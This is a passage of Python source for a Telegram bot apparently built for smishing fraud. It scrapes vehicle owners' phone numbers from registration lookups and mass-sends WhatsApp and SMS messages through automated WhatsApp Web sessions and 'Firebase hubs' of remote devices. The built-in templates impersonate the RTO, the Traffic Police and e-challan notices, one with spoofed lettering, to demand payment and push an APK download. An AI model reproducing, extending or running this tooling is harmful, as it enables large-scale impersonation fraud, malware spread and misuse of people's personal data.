    async def _monitor_login(self, uid: int, qr_path: str):
        try:
            data = self._contexts.get(uid)
            if not data:
                return
            page = data["page"]
            await page.wait_for_selector('div[id="pane-side"]', timeout=WA_QR_TIMEOUT * 1000)
            await DB.update_user(uid, wa_authenticated=1,
                                 wa_session_path=data["session_path"],
                                 wa_last_auth=int(time.time()))
            await self._close_context(uid)
        except Exception as e:
            log.debug(f"Login monitor fail {uid}: {e}")
            await self._close_context(uid)
        finally:
            if os.path.exists(qr_path):
                try:
                    os.remove(qr_path)
                except Exception:
                    pass

    async def send_message(self, uid: int, phone: str, message: str) -> tuple[bool, str]:
        if not HAS_PLAYWRIGHT:
            return False, "Playwright missing"
        try:
            data = await self._get_or_create_context(uid)
            page = data["page"]
            if page.url == "about:blank" or "web.whatsapp.com" not in page.url:
                await page.goto("https://web.whatsapp.com", timeout=60000)
                await page.wait_for_timeout(5000)
                try:
                    await page.wait_for_selector('div[id="pane-side"]', timeout=10000)
                except Exception:
                    return False, "Not logged in"
            encoded = html.escape(message)
            chat_url = f"https://web.whatsapp.com/send?phone={phone}&text={encoded}"
            await page.goto(chat_url)
            await page.wait_for_timeout(4000)
            try:
                btn = await page.wait_for_selector(
                    'button[data-testid="compose-btn-send"]', timeout=10000)
                if btn:
                    await btn.click()
                    await page.wait_for_timeout(2000)
                    return True, "sent"
            except Exception:
                pass
            try:
                await page.keyboard.press("Enter")
                await page.wait_for_timeout(2000)
                return True, "sent_enter"
            except Exception as e:
                return False, str(e)[:50]
        except Exception as e:
            return False, str(e)[:50]

    async def _worker_loop(self):
        while True:
            try:
                task = await self._queue.get()
                await self._process_wa_task(task)
            except asyncio.CancelledError:
                return
            except Exception as e:
                log.error(f"WA worker err: {e}")
            await asyncio.sleep(1)

    async def _process_wa_task(self, task: dict):
        uid = task["uid"]
        task_id = task["task_id"]
        rc_start = task["rc_start"]
        count = task["count"]
        bot = task["bot"]
        status_msg = task["status_msg"]

        user = await DB.get_user(uid)
        if user["wa_credits"] < count * WA_CREDITS_PER_SEND:
            await DB.update_wa_task(task_id, status="failed",
                                    error_message="insufficient credits")
            try:
                await status_msg.edit_text(
                    box("❌ INSUFFICIENT WA CREDITS") + "\n"
                    f"Need: {count * WA_CREDITS_PER_SEND} credits\n"
                    f"Balance: {user['wa_credits']}\n"
                    + endbox(), parse_mode="HTML")
            except Exception:
                pass
            return

        await DB.update_wa_task(task_id, status="scanning", started_at=int(time.time()))

        # Generate RC range
        try:
            rcs = gen_rc_range(rc_start, count)
        except Exception as e:
            await DB.update_wa_task(task_id, status="failed", error_message=str(e))
            try:
                await status_msg.edit_text(f"❌ Invalid RC: {e}")
            except Exception:
                pass
            return

        targets = []
        last_edit = [0.0]

        for i, rc in enumerate(rcs):
            info = await fetch_rc_info(rc)
            owner, phone, insurance = extract_rc_fields(info, rc)
            if phone:
                targets.append({"rc": rc, "phone": phone,
                                "owner": owner, "insurance": insurance})
            else:
                # FALLBACK: no phone from API → use RC number only in message
                # Store with empty phone → skip actual send, log only
                targets.append({"rc": rc, "phone": "", "owner": owner,
                                "insurance": insurance})

            if (time.time() - last_edit[0]) > PROGRESS_INTERVAL or i == len(rcs) - 1:
                last_edit[0] = time.time()
                pct = int(100 * (i + 1) / len(rcs))
                bar = "🟩" * (pct // 10) + "⬜" * (10 - pct // 10)
                phones_found = sum(1 for t in targets if t["phone"])
                try:
                    await status_msg.edit_text(
                        box("🔍 SCANNING VEHICLES") + "\n"
                        f"{bar} <b>{pct}%</b>\n"
                        f"🔍 Scanned: {i+1}/{len(rcs)}\n"
                        f"🎯 Phones Found: {phones_found}\n"
                        f"📊 RC-only fallback: {len(targets) - phones_found}\n"
                        + endbox(), parse_mode="HTML")
                except Exception:
                    pass
            await asyncio.sleep(random.uniform(0.3, 0.8))

        await DB.update_wa_task(task_id, status="sending",
                                targets_found=len(targets))

        # Filter sendable
        sendable = [t for t in targets if t["phone"]]
        if not sendable:
            await DB.update_wa_task(task_id, status="completed",
                                    completed_at=int(time.time()),
                                    error_message="no phones found")
            try:
                await status_msg.edit_text(
                    box("⚠️ NO PHONES FOUND") + "\n"
                    f"Scanned {count} RC numbers\n"
                    f"API returned no phones\n"
                    f"Fallback: RC number only (no send possible)\n"
                    + endbox(), parse_mode="HTML")
            except Exception:
                pass
            return

        msg_tpl = user["wa_custom_message"] or (
            "🚨 RTO CHALLAN NOTICE 🚨\n\n"
            "Vehicle: {rc_number}\n"
            "Owner: {owner_name}\n"
            "Status: {insurance_status}\n\n"
            "Pay ₹1 to clear now: {apk_link}"
        )

        sent = failed = 0
        for i, t in enumerate(sendable):
            try:
                msg_body = msg_tpl.format(
                    rc_number=t["rc"],
                    owner_name=t["owner"],
                    insurance_status=t["insurance"],
                    apk_link="Download APK from bot" if user["wa_apk_file_id"] else "Contact admin",
                )
            except KeyError:
                msg_body = (f"🚨 RTO CHALLAN\nVehicle: {t['rc']}\n"
                            f"Owner: {t['owner']}\nStatus: {t['insurance']}")
            ok = False
            for _ in range(WA_MAX_RETRIES):
                ok, _err = await self.send_message(uid, t["phone"], msg_body)
                if ok:
                    break
                await asyncio.sleep(3)
            if ok:
                sent += 1
                await DB.deduct_wa_credits(uid, WA_CREDITS_PER_SEND)
                await DB.update_user(uid, wa_total_sent=user["wa_total_sent"] + sent)
            else:
                failed += 1
                await DB.update_user(uid, wa_total_failed=user["wa_total_failed"] + failed)
            await DB.update_wa_task(task_id, sent=sent, failed=failed,
                                    credits_used=sent * WA_CREDITS_PER_SEND)
            if (time.time() - last_edit[0]) > PROGRESS_INTERVAL or i == len(sendable) - 1:
                last_edit[0] = time.time()
                pct = int(100 * (i + 1) / len(sendable))
                bar = "🟩" * (pct // 10) + "⬜" * (10 - pct // 10)
                try:
                    await status_msg.edit_text(
                        box("📤 SENDING WA MESSAGES") + "\n"
                        f"{bar} <b>{pct}%</b>\n"
                        f"✅ Sent: {sent}\n"
                        f"❌ Failed: {failed}\n"
                        f"📊 {i+1}/{len(sendable)}\n"
                        + endbox(), parse_mode="HTML")
                except Exception:
                    pass
            await asyncio.sleep(WA_MESSAGE_DELAY)

        await DB.update_wa_task(task_id, status="completed",
                                completed_at=int(time.time()))
        await self._close_context(uid)
        try:
            await status_msg.edit_text(
                box("✅ WA BLAST COMPLETE") + "\n"
                f"✅ Sent: {sent}\n"
                f"❌ Failed: {failed}\n"
                f"📊 Total: {len(sendable)}\n"
                f"💸 Credits used: {sent * WA_CREDITS_PER_SEND}\n"
                + endbox(), parse_mode="HTML")
        except Exception:
            pass


WA = WAManager()

# ══════════════════════════════════════════════════════════════
#  ACTIVE JOBS
# ══════════════════════════════════════════════════════════════
JOBS: dict[int, dict[str, Any]] = {}
_PENDING_START: dict[int, dict] = {}

# ══════════════════════════════════════════════════════════════
#  KEYBOARDS
# ══════════════════════════════════════════════════════════════
def kb_cc(is_admin: bool) -> InlineKeyboardMarkup:
    rows = [
        [InlineKeyboardButton(text="📥 Upload Data", callback_data="cc:upload"),
         InlineKeyboardButton(text="📝 Templates", callback_data="cc:templates")],
        [InlineKeyboardButton(text="🔥 Firebase Hub", callback_data="cc:fbhub"),
         InlineKeyboardButton(text="📊 Live Analytics", callback_data="cc:analytics")],
        [InlineKeyboardButton(text="🚀 Start Broadcast", callback_data="cc:start"),
         InlineKeyboardButton(text="⏸ Stop Broadcast", callback_data="cc:stop")],
        [InlineKeyboardButton(text="🕐 Schedule Send", callback_data="cc:schedule"),
         InlineKeyboardButton(text="🚗 MParivahan", callback_data="cc:mp")],
        [InlineKeyboardButton(text="📲 WhatsApp", callback_data="cc:wa"),
         InlineKeyboardButton(text="🏠 Main Menu", callback_data="cc:main")],
        [InlineKeyboardButton(text="❌ Close", callback_data="cc:close")],
    ]
    if is_admin:
        rows.append([
            InlineKeyboardButton(text="👥 Users", callback_data="adm:users"),
            InlineKeyboardButton(text="⚙️ Admin Settings", callback_data="adm:settings"),
        ])
        rows.append([
            InlineKeyboardButton(text="🔀 Cross Broadcast", callback_data="adm:cross"),
            InlineKeyboardButton(text="🗺️ State Broadcast", callback_data="adm:state"),
        ])
        rows.append([
            InlineKeyboardButton(text="📲 WA Monitor", callback_data="adm:wa_monitor"),
            InlineKeyboardButton(text="💬 WA Broadcast-All", callback_data="adm:wa_bcast"),
        ])
    return InlineKeyboardMarkup(inline_keyboard=rows)


def kb_reply(is_admin: bool) -> ReplyKeyboardMarkup:
    rows = [
        [KeyboardButton(text="🏠 Main Menu"), KeyboardButton(text="📥 Upload Data")],
        [KeyboardButton(text="📝 Templates"), KeyboardButton(text="🔥 Firebase Hub")],
        [KeyboardButton(text="📊 Live Analytics"), KeyboardButton(text="🚀 Start Broadcast")],
        [KeyboardButton(text="⏸ Stop Broadcast"), KeyboardButton(text="🕐 Schedule Send")],
        [KeyboardButton(text="🚗 MParivahan"), KeyboardButton(text="📲 WhatsApp")],
    ]
    if is_admin:
        rows.append([KeyboardButton(text="👥 Users"), KeyboardButton(text="⚙️ Admin Settings")])
        rows.append([KeyboardButton(text="🔀 Cross Broadcast"), KeyboardButton(text="🗺️ State Broadcast")])
        rows.append([KeyboardButton(text="📲 WA Monitor"), KeyboardButton(text="💬 WA Broadcast-All")])
    return ReplyKeyboardMarkup(keyboard=rows, resize_keyboard=True)


def kb_cancel() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text="❌ Cancel")]], resize_keyboard=True)


def kb_back_cc(is_admin: bool) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")]])


def kb_wa_main(wa_auth: bool) -> InlineKeyboardMarkup:
    rows = []
    if not wa_auth:
        rows.append([InlineKeyboardButton(text="🔐 Connect WhatsApp", callback_data="wa:auth")])
    else:
        rows.append([InlineKeyboardButton(text="🔓 Logout WA", callback_data="wa:logout")])
    rows.append([
        InlineKeyboardButton(text="📱 Upload APK", callback_data="wa:apk"),
        InlineKeyboardButton(text="💬 Presets", callback_data="wa:presets"),
    ])
    rows.append([
        InlineKeyboardButton(text="🔍 Start Scan", callback_data="wa:scan"),
        InlineKeyboardButton(text="📋 My Tasks", callback_data="wa:tasks"),
    ])
    rows.append([
        InlineKeyboardButton(text="📊 WA Stats", callback_data="wa:stats"),
        InlineKeyboardButton(text="✏️ Custom Msg", callback_data="wa:custom"),
    ])
    rows.append([InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


# ══════════════════════════════════════════════════════════════
#  FSM
# ══════════════════════════════════════════════════════════════
class S(StatesGroup):
    upload_file = State()
    upload_chat = State()
    fb_chat = State()
    fb_file = State()
    tpl_name = State()
    tpl_body = State()
    repeat_count = State()
    schedule_time = State()
    mp_data = State()
    mp_amount = State()
    mp_template_body = State()
    mp_link = State()
    wa_apk = State()
    wa_custom = State()
    wa_rc = State()
    wa_count = State()
    wa_bcast_msg = State()


# ══════════════════════════════════════════════════════════════
#  ROUTER
# ══════════════════════════════════════════════════════════════
R = Router()


async def check_join(bot: Bot, uid: int) -> bool:
    if uid in HARD_ADMINS:
        return True
    try:
        m = await bot.get_chat_member(FORCE_CH_ID, uid)
        return m.status not in ("left", "kicked", "banned", "restricted")
    except Exception:
        return True


async def cc_text(uid: int, is_admin: bool) -> str:
    tpl = await DB.get_active_template(uid)
    data = await DB.get_active_data(uid)
    fbs = (await DB.get_unique_all_urls()) if is_admin else \
          [f["url"] for f in await DB.get_user_firebases(uid)]
    tpl_label = tpl["name"] if tpl else "None"
    data_label = f"{data['filename']} ({data['row_count']:,} rows)" if data else "None"
    user = await DB.get_user(uid)
    wa_status = "🟢 Connected" if user["wa_authenticated"] else "🔴 Not Connected"
    return "\n".join([
        box("CONTROL CENTER"),
        "Welcome to <b>SmsTower Control Center</b>.",
        "Use the dashboard below to manage your bulk broadcasts.\n",
        f"✅ <b>Template:</b> {html.escape(tpl_label)}",
        f"💾 <b>Data:</b> {html.escape(data_label)}",
        f"🔥 <b>Firebase:</b> {len(fbs):,} instances active",
        f"📲 <b>WhatsApp:</b> {wa_status}\n",
        "<i>Ready for operation.</i>",
        endbox(),
    ])


@R.message(Command("start"))
async def cmd_start(msg: Message, state: FSMContext, bot: Bot):
    await state.clear()
    uid = msg.from_user.id
    is_admin = await DB.is_admin(uid)
    bot_on = (await DB.get_setting("bot_on", "1")) == "1"
    if not bot_on and not is_admin:
        await msg.answer("🔴 Bot is OFF.")
        return
    await DB.ensure_user(uid, msg.from_user.username or "")
    user = await DB.get_user(uid)
    if user["banned"]:
        await msg.answer("🚫 You are banned.")
        return
    if not await check_join(bot, uid):
        await msg.answer(f"🔒 Join first: 👉 {FORCE_CH_LINK}\nThen /start")
        return
    t = await cc_text(uid, is_admin)
    await msg.answer(t, reply_markup=kb_cc(is_admin), parse_mode="HTML")
    await msg.answer("⌨️ Fallback keyboard:", reply_markup=kb_reply(is_admin))


@R.callback_query(F.data.in_({"cc:main", "cc:refresh"}))
async def cb_cc_main(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.clear()
    is_admin = await DB.is_admin(cq.from_user.id)
    t = await cc_text(cq.from_user.id, is_admin)
    try:
        await cq.message.edit_text(t, reply_markup=kb_cc(is_admin), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer("✅")


@R.callback_query(F.data == "cc:close")
async def cb_cc_close(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.clear()
    try:
        await cq.message.delete()
    except Exception:
        await cq.message.edit_text("❌ Closed. /start to reopen.")
    await cq.answer()


# ── Upload Data ────────────────────────────────────────────
@R.callback_query(F.data == "cc:upload")
async def cb_upload(cq: CallbackQuery, state: FSMContext, bot: Bot):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="💬 Paste Numbers", callback_data="up:chat"),
         InlineKeyboardButton(text="📁 Upload File", callback_data="up:file")],
        [InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")],
    ])
    await cq.message.edit_text(
        box("UPLOAD DATA") + "\n"
        "• <b>CSV/TXT/TSV/JSON File</b> — bulk rows + placeholders\n"
        "• <b>Chat Paste</b> — quick numbers\n\n"
        "🔢 Auto-detects 10/11/12/13-digit Indian numbers\n"
        + endbox(), reply_markup=kb, parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "up:file")
async def cb_up_file(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.set_state(S.upload_file)
    await cq.message.edit_text(
        box("UPLOAD FILE") + "\n"
        "📁 Send <b>.csv / .txt / .tsv / .json</b>\n"
        "CSV header optional. Phone column auto-detected.\n"
        + endbox(),
        reply_markup=kb_back_cc(await DB.is_admin(cq.from_user.id)),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "up:chat")
async def cb_up_chat(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.set_state(S.upload_chat)
    await cq.message.edit_text(
        box("PASTE NUMBERS") + "\n"
        "Send numbers in any format:\n"
        "• 9876543210\n• +919876543210\n• 919876543210\n"
        + endbox(),
        reply_markup=kb_back_cc(await DB.is_admin(cq.from_user.id)),
        parse_mode="HTML")
    await cq.answer()


# ── Templates ──────────────────────────────────────────────
@R.callback_query(F.data == "cc:templates")
async def cb_tpls(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    tpls = await DB.list_templates(uid)
    active = await DB.get_active_template(uid)
    lines = [box("TEMPLATE LIBRARY"), ""]
    if active:
        lines.append(f"✅ <b>Active:</b> {html.escape(active['name'])}")
        lines.append(f"💬 {html.escape(active['body'][:200])}\n")
    lines.append(f"📦 <b>Saved:</b> {len(tpls)}")
    lines.append("<i>Neeche se choose karo.</i>")
    lines.append(endbox())
    rows = []
    for t in tpls[:8]:
        mk = "✅" if active and t["id"] == active["id"] else "📝"
        rows.append([
            InlineKeyboardButton(text=f"{mk} {t['name'][:22]}",
                                 callback_data=f"tpl:sel:{t['id']}"),
            InlineKeyboardButton(text="🗑", callback_data=f"tpl:del:{t['id']}"),
        ])
    rows.append([InlineKeyboardButton(text="➕ Create New", callback_data="tpl:new")])
    rows.append([InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")])
    try:
        await cq.message.edit_text("\n".join(lines),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer()


@R.callback_query(F.data.startswith("tpl:sel:"))
async def cb_tpl_sel(cq: CallbackQuery, state: FSMContext, bot: Bot):
    tid = int(cq.data.split(":")[2])
    t = await DB.get_template(tid)
    if not t or t["uid"] != cq.from_user.id:
        await cq.answer("❌ Not found", show_alert=True)
        return
    await DB.set_pref(cq.from_user.id, active_template_id=tid)
    await cq.answer(f"✅ Active: {t['name']}", show_alert=True)
    await cb_tpls(cq, state, bot)


@R.callback_query(F.data.startswith("tpl:del:"))
async def cb_tpl_del(cq: CallbackQuery, state: FSMContext, bot: Bot):
    tid = int(cq.data.split(":")[2])
    ok = await DB.delete_template(cq.from_user.id, tid)
    await cq.answer("🗑 Deleted" if ok else "❌ Not found", show_alert=True)
    await cb_tpls(cq, state, bot)


@R.callback_query(F.data == "tpl:new")
async def cb_tpl_new(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.set_state(S.tpl_name)
    await cq.message.edit_text(
        box("NEW TEMPLATE — STEP 1/2") + "\n"
        "Send template <b>name</b>:\n"
        "Example: <code>21 DEC</code>\n" + endbox(),
        reply_markup=kb_back_cc(await DB.is_admin(cq.from_user.id)),
        parse_mode="HTML")
    await cq.answer()


# ── Firebase Hub ───────────────────────────────────────────
@R.callback_query(F.data == "cc:fbhub")
async def cb_fbhub(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    is_admin = await DB.is_admin(uid)
    if is_admin:
        all_fbs = await DB.get_all_firebases()
        seen, fbs = set(), []
        for fb in all_fbs:
            if fb["url"] not in seen:
                seen.add(fb["url"])
                fbs.append(fb)
    else:
        fbs = await DB.get_user_firebases(uid)
    lines = [
        box("FIREBASE HUB"),
        f"🔥 <b>Active:</b> {len(fbs):,}",
        f"👤 <b>Mode:</b> {'🌐 GLOBAL' if is_admin else '🔒 Personal'}\n",
    ]
    if fbs:
        for i, fb in enumerate(fbs[:10]):
            lines.append(f"{i+1}. <code>{html.escape(fb['url'][:55])}</code>")
        if len(fbs) > 10:
            lines.append(f"... +{len(fbs)-10} more")
    else:
        lines.append("<i>No firebase added yet.</i>")
    lines.append(endbox())
    rows = [
        [InlineKeyboardButton(text="💬 Add via Chat", callback_data="fb:chat"),
         InlineKeyboardButton(text="📁 Add via File", callback_data="fb:file")],
    ]
    for fb in fbs[:6]:
        rows.append([
            InlineKeyboardButton(
                text=f"🔥 {fb['url'].split('//')[-1][:26]}",
                callback_data="noop"),
            InlineKeyboardButton(text="🗑", callback_data=f"fb:del:{fb['id']}"),
        ])
    rows.append([InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")])
    try:
        await cq.message.edit_text("\n".join(lines),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer()


@R.callback_query(F.data == "fb:chat")
async def cb_fb_chat(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.set_state(S.fb_chat)
    await cq.message.edit_text(
        box("ADD FIREBASE — CHAT") + "\n"
        "Paste Firebase URLs (multiple allowed):\n\n"
        "<code>https://project1.firebaseio.com</code>\n"
        + endbox(),
        reply_markup=kb_back_cc(await DB.is_admin(cq.from_user.id)),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "fb:file")
async def cb_fb_file(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.set_state(S.fb_file)
    await cq.message.edit_text(
        box("ADD FIREBASE — FILE") + "\n"
        "Upload .txt / .csv / .json file with URLs.\n" + endbox(),
        reply_markup=kb_back_cc(await DB.is_admin(cq.from_user.id)),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data.startswith("fb:del:"))
async def cb_fb_del(cq: CallbackQuery, state: FSMContext, bot: Bot):
    fid = int(cq.data.split(":")[2])
    ok = await DB.remove_firebase(cq.from_user.id, fid)
    await cq.answer("🗑 Removed" if ok else "❌ Not found", show_alert=True)
    await cb_fbhub(cq, state, bot)


# ── Live Analytics ─────────────────────────────────────────
@R.callback_query(F.data == "cc:analytics")
async def cb_analytics(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    is_admin = await DB.is_admin(uid)
    await cq.answer("📊 Scanning...")
    fb_urls = (await DB.get_unique_all_urls()) if is_admin else \
              [f["url"] for f in await DB.get_user_firebases(uid)]
    if not fb_urls:
        await cq.message.edit_text(
            box("LIVE ANALYTICS") + "\n📭 No firebases.\n" + endbox(),
            reply_markup=kb_back_cc(is_admin), parse_mode="HTML")
        return
    try:
        await cq.message.edit_text(
            box("GETTING ALL FIREBASE DEVICES") + "\n"
            "📡 <i>Scanning live hubs...</i>\n\n⏳ Starting...\n" + endbox(),
            parse_mode="HTML")
    except TelegramBadRequest:
        pass
    last = [0.0]

    async def prog(s, t):
        now = time.time()
        if now - last[0] < PROGRESS_INTERVAL and s < t:
            return
        last[0] = now
        pct = int(100 * s / t) if t else 0
        bar = "🟩" * (pct // 10) + "⬜" * (10 - pct // 10)
        try:
            await cq.message.edit_text(
                box("GETTING ALL FIREBASE DEVICES") + "\n"
                "📡 <i>Scanning live hubs...</i>\n\n"
                f"{bar} <b>{pct}%</b>\n"
                f"🔍 Scanned: <b>{s:,}</b> / <b>{t:,}</b> hubs\n\n"
                "━━━━━━━━━━━━━━━━━━━━━━\n"
                "📊 <i>Checking online devices...</i>\n"
                "⚡ <i>Calculating capacity...</i>\n" + endbox(),
                parse_mode="HTML")
        except TelegramBadRequest:
            pass

    devices, online = await scan_firebases(fb_urls, prog)
    cap = online * CAPACITY_PER_DEVICE
    job = JOBS.get(uid)
    job_info = "⚪ Idle"
    if job and not job.get("done", False):
        job_info = f"🟢 {job.get('sent',0)}/{job.get('total',0)}"

    t = (
        box("LIVE ANALYTICS") + "\n"
        f"🔥 <b>Active Firebases:</b> {len(fb_urls):,}\n"
        f"📱 <b>Online Devices:</b> {online:,}\n"
        f"⚡ <b>Available Capacity:</b> {cap:,} SMS\n"
        f"🎯 <b>Per Device:</b> {CAPACITY_PER_DEVICE}\n"
        f"📡 <b>Job:</b> {job_info}\n"
        f"🕐 <b>IST:</b> {ist_now()}\n" + endbox())
    try:
        await cq.message.edit_text(t, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔄 Refresh", callback_data="cc:analytics")],
            [InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")],
        ]), parse_mode="HTML")
    except TelegramBadRequest:
        pass


# ── Start Broadcast ────────────────────────────────────────
@R.callback_query(F.data == "cc:start")
async def cb_start(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    is_admin = await DB.is_admin(uid)
    data = await DB.get_active_data(uid)
    tpl = await DB.get_active_template(uid)
    if not data:
        await cq.answer("❌ Upload data first!", show_alert=True)
        return
    if not tpl:
        await cq.answer("❌ Select template first!", show_alert=True)
        return
    fb_urls = (await DB.get_unique_all_urls()) if is_admin else \
              [f["url"] for f in await DB.get_user_firebases(uid)]
    if not fb_urls:
        await cq.answer("❌ No firebase!", show_alert=True)
        return
    await state.update_data(bc_data_id=data["id"], bc_tpl_id=tpl["id"],
                            bc_fb_urls=fb_urls)
    await state.set_state(S.repeat_count)
    await cq.message.edit_text(
        box("SMS REPEAT COUNT") + "\n"
        "📨 Har number ko kitne SMS bhejne hain?\n\n"
        "• 1 = ek SMS per number\n"
        "• 3 = teen SMS per number\n\n"
        "Send a number between <b>1</b> and <b>50</b>.\n" + endbox(),
        reply_markup=kb_back_cc(is_admin), parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "cc:stop")
async def cb_stop(cq: CallbackQuery, state: FSMContext, bot: Bot):
    job = JOBS.get(cq.from_user.id)
    if not job or job.get("done"):
        await cq.answer("ℹ️ No active job.", show_alert=True)
        return
    job["cancelled"] = True
    await cq.answer("⏸ Stop signal sent.", show_alert=True)


@R.callback_query(F.data == "cc:schedule")
async def cb_schedule(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    is_admin = await DB.is_admin(uid)
    data = await DB.get_active_data(uid)
    tpl = await DB.get_active_template(uid)
    if not data or not tpl:
        await cq.answer("❌ Data + Template required!", show_alert=True)
        return
    fb_urls = (await DB.get_unique_all_urls()) if is_admin else \
              [f["url"] for f in await DB.get_user_firebases(uid)]
    if not fb_urls:
        await cq.answer("❌ No firebase!", show_alert=True)
        return
    await state.update_data(bc_data_id=data["id"], bc_tpl_id=tpl["id"],
                            bc_fb_urls=fb_urls)
    await state.set_state(S.repeat_count)
    await cq.message.edit_text(
        box("SCHEDULE — STEP 1/2") + "\n"
        f"📄 File: {html.escape(data['filename'])}\n"
        f"📝 Template: {html.escape(tpl['name'])}\n\n"
        "📨 Har number ko kitne SMS? (1-50)\n" + endbox(),
        reply_markup=kb_back_cc(is_admin), parse_mode="HTML")
    await cq.answer()


# ── MParivahan ─────────────────────────────────────────────
@R.callback_query(F.data == "cc:mp")
async def cb_mp(cq: CallbackQuery, state: FSMContext, bot: Bot):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="💬 Chat Paste", callback_data="mp:chat"),
         InlineKeyboardButton(text="📁 Upload File", callback_data="mp:file")],
        [InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")],
    ])
    await cq.message.edit_text(
        box("MPARIVAHAN BROADCAST") + "\n"
        "🚗 Vehicle → Phone personalized broadcast\n\n"
        "📋 Format:\n"
        "<code>UP20BW0472 | 6395325488</code>\n"
        "<code>UP20BW0463 | 8410048325</code>\n\n"
        "Data kaise dena hai?\n" + endbox(),
        reply_markup=kb, parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "mp:chat")
async def cb_mp_chat(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.set_state(S.mp_data)
    await cq.message.edit_text(
        box("MPARIVAHAN — CHAT PASTE") + "\n"
        "📋 Har line: <code>VEHICLE | PHONE</code>\n\n"
        "<code>UP20BW0472 | 6395325488</code>\n"
        "Separators: | , tab, space\n"
        + endbox(),
        reply_markup=kb_back_cc(await DB.is_admin(cq.from_user.id)),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "mp:file")
async def cb_mp_file(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.set_state(S.mp_data)
    await state.update_data(mp_source="file")
    await cq.message.edit_text(
        box("MPARIVAHAN — FILE") + "\n"
        "📁 Send .txt / .csv / .tsv file\n"
        "Har line: <code>VEHICLE | PHONE</code>\n" + endbox(),
        reply_markup=kb_back_cc(await DB.is_admin(cq.from_user.id)),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data.startswith("mp:tpl:"))
async def cb_mp_tpl(cq: CallbackQuery, state: FSMContext, bot: Bot):
    choice = cq.data.split(":")[2]
    if choice == "police":
        await state.update_data(
            mp_tpl_name="Traffic Police Violation",
            mp_tpl_body=("Traffic Police: Violation of INR {AMOUNT} generated for vehicle {VEHICLE}.\n"
                         "Check status: {LINK}"),
            mp_amount=2500)
        await state.set_state(S.mp_amount)
        await cq.message.edit_text(
            box("TRAFFIC POLICE TEMPLATE") + "\n"
            "📝 Preview:\n"
            "Traffic Police: Violation of INR {AMOUNT} for vehicle {VEHICLE}.\n"
            "Check status: {LINK}\n\n"
            "💰 Amount (INR)? Send number (default <b>2500</b>):\n"
            + endbox(), parse_mode="HTML")
    elif choice == "echallan":
        await state.update_data(
            mp_tpl_name="E-Challan Alert",
            mp_tpl_body=("Alert E-ChaIIan INR.{AMOUNT} Generated: Vehicle no. {VEHICLE}\n"
                         "Challan no.{CHALLAN} paynow: {LINK} RTO.MoRTH"),
            mp_amount=1000)
        await state.set_state(S.mp_amount)
        await cq.message.edit_text(
            box("E-CHALLAN TEMPLATE") + "\n"
            "📝 Preview:\n"
            "Alert E-ChaIIan INR.{AMOUNT} Generated: Vehicle no. {VEHICLE}\n"
            "Challan no.{CHALLAN} paynow: {LINK} RTO.MoRTH\n\n"
            "💰 Amount (INR)? Send number (default <b>1000</b>):\n"
            + endbox(), parse_mode="HTML")
    elif choice == "custom":
        await state.set_state(S.mp_template_body)
        await cq.message.edit_text(
            box("CUSTOM TEMPLATE") + "\n"
            "Apna template likho. Placeholders:\n"
            "• <code>{VEHICLE}</code> — vehicle number\n"
            "• <code>{LINK}</code> — link (next step)\n"
            "• <code>{NUMBER}</code> — phone number\n"
            "• <code>{CHALLAN}</code> — auto-random challan\n"
            "• <code>{AMOUNT}</code> — optional amount\n\n"
            "Example:\n"
            "<code>Hi, {VEHICLE} ka challan hai. Pay: {LINK}</code>\n"
            + endbox(), parse_mode="HTML")
    await cq.answer()


# ── WhatsApp Control Center ────────────────────────────────
@R.callback_query(F.data == "cc:wa")
async def cb_wa(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    user = await DB.get_user(uid)
    wa_auth = bool(user["wa_authenticated"])
    status_line = "🟢 Connected" if wa_auth else "🔴 Not Connected"
    if user["wa_last_auth"]:
        status_line += f"\n   Last: {fmt_ist(user['wa_last_auth'])}"
    text = (
        box("📲 WHATSAPP BROADCAST") + "\n"
        f"💎 <b>WhatsApp Automation Center</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"👤 <b>User:</b> @{html.escape(user['username'] or 'unknown')}\n"
